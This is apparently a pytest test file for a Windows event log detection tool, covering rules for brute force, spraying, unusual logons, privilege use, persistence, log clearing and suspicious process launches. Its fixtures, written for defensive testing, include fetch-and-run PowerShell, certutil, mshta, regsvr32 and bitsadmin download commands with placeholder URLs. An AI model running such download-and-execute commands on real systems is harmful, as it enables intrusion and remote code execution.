from __future__ import annotations

import pytest
from conftest import ev

from win_evtx_lite.detections import (
    Options,
    detect_brute_force,
    detect_special_privileges,
    detect_unusual_logon,
    filter_severity,
    scan,
)
from win_evtx_lite.synth import HARMLESS_B64

NO_BASELINE = Options(baseline_hours=0)


def ids(findings):
    return sorted({f.rule_id for f in findings})


def fail(m, user="bob", ip="203.0.113.7", **kw):
    return ev(4625, m, TargetUserName=user, IpAddress=ip, LogonType=3, **kw)


def ok(m, user="bob", ip="203.0.113.7", ltype=3, **kw):
    return ev(4624, m, TargetUserName=user, IpAddress=ip, LogonType=ltype, **kw)


# ---------------------------------------------------------------- WEL-001 brute force


def test_brute_force_then_success_is_high():
    events = [fail(i * 0.5) for i in range(6)] + [ok(4)]
    f = detect_brute_force(events, Options())
    assert len(f) == 1 and f[0].severity == "high" and len(f[0].events) == 7


def test_brute_force_without_success_is_medium():
    f = detect_brute_force([fail(i) for i in range(5)], Options())
    assert len(f) == 1 and f[0].severity == "medium"


def test_mistype_twice_is_not_brute_force():
    events = [fail(0, ip="127.0.0.1"), fail(0.2, ip="127.0.0.1"), ok(0.4, ip="127.0.0.1")]
    assert detect_brute_force(events, Options()) == []


def test_brute_force_failures_spread_out_do_not_fire():
    assert detect_brute_force([fail(i * 15) for i in range(6)], Options()) == []


def test_brute_force_groups_by_source():
    events = [fail(i, ip=f"203.0.113.{i}") for i in range(8)]
    assert detect_brute_force(events, Options()) == []


def test_brute_force_ignores_machine_accounts():
    assert detect_brute_force([fail(i, user="WS1$") for i in range(9)], Options()) == []


# ---------------------------------------------------------------- WEL-002 spray (rule)


def test_spray_one_source_many_accounts():
    events = [fail(i * 0.5, user=f"user{i}", ip="203.0.113.50") for i in range(6)]
    assert "WEL-002" in ids(scan(events, opts=NO_BASELINE))


def test_spray_needs_distinct_accounts_and_ignores_local():
    events = [fail(i * 0.5, user=f"user{i}", ip="127.0.0.1") for i in range(6)]
    assert "WEL-002" not in ids(scan(events, opts=NO_BASELINE))


# ---------------------------------------------------------------- WEL-003 unusual logon


def test_new_rdp_source_after_baseline():
    base = [ok(0, user="adm", ip="198.51.100.5", ltype=10)]
    later = [ok(26 * 60, user="adm", ip="203.0.113.9", ltype=10)]
    f = detect_unusual_logon(base + later, Options(baseline_hours=24))
    assert len(f) == 1 and f[0].events[0].ip == "203.0.113.9"


def test_known_source_after_baseline_not_flagged():
    events = [ok(0, user="adm", ip="198.51.100.5", ltype=10),
              ok(30 * 60, user="adm", ip="198.51.100.5", ltype=10)]
    assert detect_unusual_logon(events, Options(baseline_hours=24)) == []


def test_type3_seen_does_not_cover_rdp_from_same_ip():
    events = [ok(0, user="u", ip="198.51.100.9", ltype=3),
              ok(30 * 60, user="u", ip="198.51.100.9", ltype=10)]
    assert len(detect_unusual_logon(events, Options(baseline_hours=24))) == 1


def test_unusual_logon_ignores_interactive_local_and_machine():
    events = [ok(30 * 60, ltype=2, ip="127.0.0.1"), ok(31 * 60, ip="::1"),
              ok(32 * 60, user="SRV$", ip="198.51.100.1")]
    events.insert(0, ok(0, user="x", ip="198.51.100.200"))
    assert detect_unusual_logon(events, Options(baseline_hours=24)) == []


def test_unusual_logon_flags_only_first_time():
    events = [ok(0, user="z", ip="198.51.100.2"), ok(25 * 60, ip="203.0.113.3"),
              ok(26 * 60, ip="203.0.113.3")]
    assert len(detect_unusual_logon(events, Options(baseline_hours=24))) == 1


# ---------------------------------------------------------------- WEL-005 special privileges


def priv(m, user, sid="S-1-5-21-9-9-9-1500"):
    return ev(4672, m, SubjectUserName=user, SubjectUserSid=sid,
              PrivilegeList="SeDebugPrivilege SeBackupPrivilege")


def test_special_privileges_for_standard_user():
    f = detect_special_privileges([priv(0, "dave.li")], NO_BASELINE)
    assert len(f) == 1 and "dave.li" in f[0].explanation


@pytest.mark.parametrize("user,sid", [("SYSTEM", "S-1-5-18"), ("DC01$", "S-1-5-21-1"),
                                      ("adm-grace", "S-1-5-21-2"), ("LOCAL SERVICE", "S-1-5-19"),
                                      ("DWM-1", "S-1-5-90-0-1")])
def test_special_privileges_skips_service_machine_and_admin_names(user, sid):
    assert detect_special_privileges([priv(0, user, sid)], NO_BASELINE) == []


def test_special_privileges_admin_list_and_baseline_learning():
    assert detect_special_privileges([priv(0, "ops.jane")],
                                     Options(baseline_hours=0, admins={"Ops.Jane"})) == []
    learned = [priv(0, "ops.kim"), priv(30 * 60, "ops.kim")]
    assert detect_special_privileges(learned, Options(baseline_hours=24)) == []


# ---------------------------------------------------------------- rule-based detections


@pytest.mark.parametrize("event,rule", [
    (ev(4648, SubjectUserName="dave.li", TargetUserName="adm-grace",
        TargetServerName="localhost"), "WEL-004"),
    (ev(7045, channel="System", provider="Service Control Manager", ServiceName="u",
        ImagePath=r"C:\Users\c\AppData\Local\Temp\u.exe"), "WEL-006"),
    (ev(4697, ServiceName="u", ServiceFileName=r"%COMSPEC% /c powershell -enc AAAA"), "WEL-006"),
    (ev(7045, channel="System", provider="Service Control Manager", ServiceName="r",
        ImagePath=r"\\WS-0001\ADMIN$\r.exe"), "WEL-006"),
    (ev(4698, SubjectUserName="bob", TaskName=r"\Updater", TaskContent="<Command>x</Command>"),
     "WEL-007"),
    (ev(4698, SubjectUserName="bob", TaskName=r"\Vendor\Sync",
        TaskContent=r"<Command>C:\Users\bob\AppData\Roaming\s.exe</Command>"), "WEL-007"),
    (ev(1102, provider="Microsoft-Windows-Eventlog", SubjectUserName="x"), "WEL-008"),
    (ev(104, channel="System", provider="Microsoft-Windows-Eventlog", SubjectUserName="x"),
     "WEL-008"),
    (ev(4720, TargetUserName="helpdesk-tmp", SubjectUserName="bob"), "WEL-009"),
    (ev(4722, TargetUserName="helpdesk-tmp", SubjectUserName="bob"), "WEL-009"),
    (ev(4732, TargetUserName="Administrators", SubjectUserName="bob"), "WEL-010"),
    (ev(4728, TargetUserName="Domain Admins", SubjectUserName="bob"), "WEL-010"),
    (ev(4756, TargetUserName="Enterprise Admins", SubjectUserName="bob"), "WEL-010"),
    (ev(4104, ScriptBlockText=f"powershell -EncodedCommand {HARMLESS_B64}"), "WEL-011"),
    (ev(4104, ScriptBlockText="IEX (New-Object Net.WebClient).DownloadString('<url>')"),
     "WEL-011"),
    (ev(4104, ScriptBlockText="# AMSI-BYPASS-MARKER-EXAMPLE"), "WEL-011"),
    (ev(4104, ScriptBlockText="[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s))"),
     "WEL-011"),
    (ev(4688, NewProcessName=r"C:\Windows\System32\certutil.exe",
        CommandLine="certutil -urlcache -f <url> o.txt"), "WEL-012"),
    (ev(4688, NewProcessName=r"C:\Windows\System32\mshta.exe",
        CommandLine="mshta https://example.invalid/x.hta"), "WEL-012"),
    (ev(4688, NewProcessName=r"C:\Windows\System32\regsvr32.exe",
        CommandLine="regsvr32 /s /i:https://example.invalid/x.sct scrobj.dll"), "WEL-012"),
    (ev(4688, NewProcessName=r"C:\Windows\System32\bitsadmin.exe",
        CommandLine="bitsadmin /transfer j <url> C:\\t\\x"), "WEL-012"),
    (ev(4688, NewProcessName=r"C:\Windows\System32\wbem\wmic.exe",
        CommandLine="wmic /node:WS-0002 process call create notepad"), "WEL-012"),
])
def test_rule_detection_fires(event, rule):
    assert rule in ids(scan([event], opts=NO_BASELINE))


@pytest.mark.parametrize("event", [
    ev(4648, SubjectUserName="WS-0001$", TargetUserName="-", TargetServerName="localhost"),
    ev(7045, channel="System", provider="Service Control Manager", ServiceName="agent",
       ImagePath=r'"C:\Program Files\ExampleVendor\agentsvc.exe" -service'),
    ev(4697, ServiceName="agent", ServiceFileName=r"%windir%\system32\svchost.exe -k apphost"),
    ev(4698, SubjectUserName="SYSTEM", TaskName=r"\Microsoft\Windows\Defrag\ScheduledDefrag",
       TaskContent=r"<Command>%windir%\system32\defrag.exe</Command>"),
    ev(4104, ScriptBlockText="Get-Service | Where-Object Status -eq Running"),
    ev(4104, ScriptBlockText="[Convert]::ToBase64String($bytes)"),
    ev(4104, ScriptBlockText="Write-Output 'executive summary'"),
    ev(4728, TargetUserName="Marketing-Share-RW", SubjectUserName="adm-heidi"),
    ev(4720, TargetUserName="WS-0099$", SubjectUserName="adm-heidi"),
    ev(4688, NewProcessName=r"C:\Windows\System32\certutil.exe",
       CommandLine="certutil -hashfile a.msi SHA256"),
    ev(4688, NewProcessName=r"C:\Windows\System32\rundll32.exe",
       CommandLine="rundll32.exe shell32.dll,Control_RunDLL desk.cpl"),
    ev(4688, NewProcessName=r"C:\Users\Public\cu.exe", CommandLine="cu.exe -urlcache -f x"),
])
def test_hard_negatives_do_not_fire(event):
    assert scan([event], opts=NO_BASELINE) == []


def test_4104_never_counts_as_log_clear():
    events = [ev(4104, channel="Microsoft-Windows-PowerShell/Operational",
                 provider="Microsoft-Windows-PowerShell", ScriptBlockText="Get-Date")]
    assert "WEL-008" not in ids(scan(events, opts=NO_BASELINE))


def test_filter_severity_and_scan_sorting():
    events = [ev(4720, 0, TargetUserName="a"), ev(1102, 1, provider="Eventlog")]
    findings = scan(events, opts=NO_BASELINE)
    assert [f.rule_id for f in findings] == ["WEL-009", "WEL-008"]
    assert [f.rule_id for f in filter_severity(findings, "high")] == ["WEL-008"]


def test_scan_without_stateful_and_without_rules():
    events = [fail(i * 0.5) for i in range(6)] + [ok(4)]
    assert ids(scan(events, rules=[], opts=NO_BASELINE, stateful=True)) == ["WEL-001",
                                                                             "WEL-003"]
    assert scan(events, rules=[], stateful=False) == []
